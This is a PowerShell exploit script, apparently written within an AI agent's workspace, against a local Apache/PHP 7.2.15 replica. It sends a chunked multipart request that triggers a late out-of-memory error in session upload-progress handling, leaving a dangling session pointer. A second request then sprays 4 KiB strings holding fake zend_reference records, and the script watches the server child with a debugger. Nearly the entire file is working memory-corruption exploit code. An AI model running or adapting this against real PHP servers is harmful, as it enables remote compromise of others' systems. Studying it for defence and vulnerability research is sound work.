# s3e.ps1 -- late-OOM producer + 4 KiB live-reference spray consumer.
# Producer leaves PS(http_session_vars) at chunk+0x969a8 (page 150, off 0x9a8)
# on the current 7.2.15 x86 heap shape.  Consumer values are 4080-byte
# zend_strings whose 4096-byte allocations each occupy one whole page; fake
# zend_reference records at data+8+24k therefore cover every 24-aligned offset.
param(
  [string]$Out="s3e",
  [string]$Sid="stagesid0123456789abcdefgh",
  [int]$Fillers=1001,
  [int]$Big=7300000,
  [int]$N=4000,
  [int]$VLen=175,
  [uint32]$S=0x41414141,
  [string]$ConsSid="consumersid0123456789abcde",
  [string]$Path="/cons/trig.php",
  [int]$DbgSecs=45
)
$ErrorActionPreference='SilentlyContinue'
$Root="C:\Users\eq59\Documents\deepseek-harness\default-workspace\t238\replica"
$log="$Root\Apache24\logs\error.log"
$enc=[Text.Encoding]::ASCII
$Count=$N
$line=(Select-String -Path "$Root\php\php.ini" -Pattern '^session\.name').Line
$sn=$line.Substring('session.name = '.Length).Trim().Trim('"')
$sp=Join-Path $Root "tmp\sess_$Sid"; [IO.File]::WriteAllBytes($sp,@())
$rst = & pwsh -NoProfile -File .\restart_apache2.ps1 2>&1 | Select-Object -Last 1
Start-Sleep -Milliseconds 700
$m=[regex]::Match($rst,'CHILD=(\d+)'); $child=if($m.Success){[int]$m.Groups[1].Value}else{0}
Write-Output "RESTART $rst"
if(-not $child){ Write-Output 'NOCHILD'; exit 1 }
Remove-Item ".\$Out.dbg.out.txt",".\$Out.dbg.err.txt" -ErrorAction SilentlyContinue
$dp=Start-Process -FilePath "py" -ArgumentList '-3','.\dbg13.py',"$child","$DbgSecs" -RedirectStandardOutput ".\$Out.dbg.out.txt" -RedirectStandardError ".\$Out.dbg.err.txt" -PassThru -WindowStyle Hidden
Start-Sleep -Milliseconds 2200

function NewConn {
  $c=New-Object System.Net.Sockets.TcpClient
  $c.Connect('127.0.0.1',8080); $c.SendTimeout=900000; $c.ReceiveTimeout=900000
  return $c
}
function EmitChunk($st,[byte[]]$d){
  $hh=$enc.GetBytes(("{0:X}`r`n" -f $d.Length))
  $st.Write($hh,0,$hh.Length); $st.Write($d,0,$d.Length)
  $cr=$enc.GetBytes("`r`n"); $st.Write($cr,0,2); $st.Flush()
}

# ---- producer: late OOM in /cons ----
$b="o_"+([Guid]::NewGuid().ToString("N").Substring(0,8))
$c=NewConn; $st=$c.GetStream()
$hdr=$enc.GetBytes("POST $Path HTTP/1.1`r`nHost: 127.0.0.1`r`nContent-Type: multipart/form-data; boundary=$b`r`nTransfer-Encoding: chunked`r`nConnection: close`r`n`r`n")
$st.Write($hdr,0,$hdr.Length); $st.Flush()
for($i=0;$i -lt $Fillers;$i++){
  $nm="f"+$i.ToString('D4')
  EmitChunk $st $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"$nm`"`r`n`r`nx`r`n")
}
EmitChunk $st $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"$sn`"`r`n`r`n$Sid`r`n")
EmitChunk $st $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"PHP_SESSION_UPLOAD_PROGRESS`"`r`n`r`nprogress`r`n")
EmitChunk $st $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"z`"; filename=`"z.txt`"`r`nContent-Type: application/octet-stream`r`n`r`nX`r`n")
EmitChunk $st $enc.GetBytes("--$b`r`nContent-Disposition: form-data; name=`"big`"`r`n`r`n")
$chunk=New-Object byte[] (64*1024); for($k=0;$k -lt $chunk.Length;$k++){$chunk[$k]=0x42}
$left=$Big
while($left -gt 0){ $nn=[Math]::Min($left,$chunk.Length); if($nn -eq $chunk.Length){ EmitChunk $st $chunk } else { EmitChunk $st $chunk[0..($nn-1)] }; $left-=$nn }
EmitChunk $st $enc.GetBytes("`r`n--$b--`r`n")
$e=$enc.GetBytes("0`r`n`r`n"); $st.Write($e,0,$e.Length); $st.Flush()
# Consume the error response without waiting forever.
$st.ReadTimeout=15000
try { $rb=New-Object IO.MemoryStream; $null=$st.CopyTo($rb); $pb=$rb.ToArray() } catch { $pb=@() }
$c.Close()
Write-Output "PRODUCER resp=$($pb.Length)"
Start-Sleep -Milliseconds 250

# ---- consumer: 4 KiB carriers ----
$v=New-Object byte[] $VLen
for($k=0;$k -lt $v.Length;$k++){ $v[$k]=0x52 }
$o=8
while($o+16 -le $VLen){
  [BitConverter]::GetBytes([uint32]1).CopyTo($v,$o+0)
  [BitConverter]::GetBytes([uint32]0x0A).CopyTo($v,$o+4)
  [BitConverter]::GetBytes([uint32]$S).CopyTo($v,$o+8)
  [BitConverter]::GetBytes([uint32]0).CopyTo($v,$o+12)
  if($o+20 -le $VLen){ [BitConverter]::GetBytes([uint32]0x1407).CopyTo($v,$o+16) }
  if($o+24 -le $VLen){ [BitConverter]::GetBytes([uint32]0).CopyTo($v,$o+20) }
  $o+=24
}
$b2="k_"+([Guid]::NewGuid().ToString("N").Substring(0,8))
$ms=New-Object IO.MemoryStream
function W([byte[]]$d){$ms.Write($d,0,$d.Length)}
function WS([string]$s){W($enc.GetBytes($s))}
for($i=0;$i -lt $Count;$i++){
  $nm="ref$($i.ToString('D5'))"
  WS("--$b2`r`nContent-Disposition: form-data; name=`"$nm`"`r`n`r`n")
  W $v
  WS("`r`n")
}
WS("--$b2`r`nContent-Disposition: form-data; name=`"$sn`"`r`n`r`n$ConsSid`r`n")
WS("--$b2`r`nContent-Disposition: form-data; name=`"PHP_SESSION_UPLOAD_PROGRESS`"`r`n`r`nprogress`r`n")
WS("--$b2--`r`n")
$body=$ms.ToArray(); [IO.File]::WriteAllBytes(".\$Out.body.bin",$body)
Write-Output "CONS body=$($body.Length) boundary=$b2 S=0x$($S.ToString('X8'))"
$cp=Start-Process -FilePath "pwsh" -ArgumentList '-NoProfile','-File','.\client.ps1','-BodyPath',".\$Out.body.bin",'-Boundary',$b2,'-Out',".\$Out.resp.bin",'-TimeoutMs','45000','-Path',$Path -RedirectStandardOutput ".\$Out.client.out.txt" -RedirectStandardError ".\$Out.client.err.txt" -PassThru -WindowStyle Hidden
if(-not $cp.WaitForExit(50000)){ Stop-Process -Id $cp.Id -Force }
Get-Content ".\$Out.client.out.txt" -ErrorAction SilentlyContinue
if($dp){ if(-not $dp.WaitForExit(($DbgSecs+8)*1000)){ Stop-Process -Id $dp.Id -Force } }
Start-Sleep -Milliseconds 300
Write-Output "=== $Out.dbg.out (tail) ==="
if(Test-Path ".\$Out.dbg.out.txt"){ Get-Content ".\$Out.dbg.out.txt" | Select-Object -Last 180 }
if(Test-Path ".\$Out.dbg.err.txt"){ $x=Get-Content ".\$Out.dbg.err.txt" -Raw; if($x){ Write-Output "=== dbg.err ==="; Write-Output $x } }
Write-Output '=== error.log tail ==='
if(Test-Path $log){ Get-Content $log -Tail 10 | ForEach-Object { $_.Substring(0,[Math]::Min(240,$_.Length)) } }
Write-Output "childAlive=$([bool](Get-Process -Id $child -ErrorAction SilentlyContinue)) child=$child"
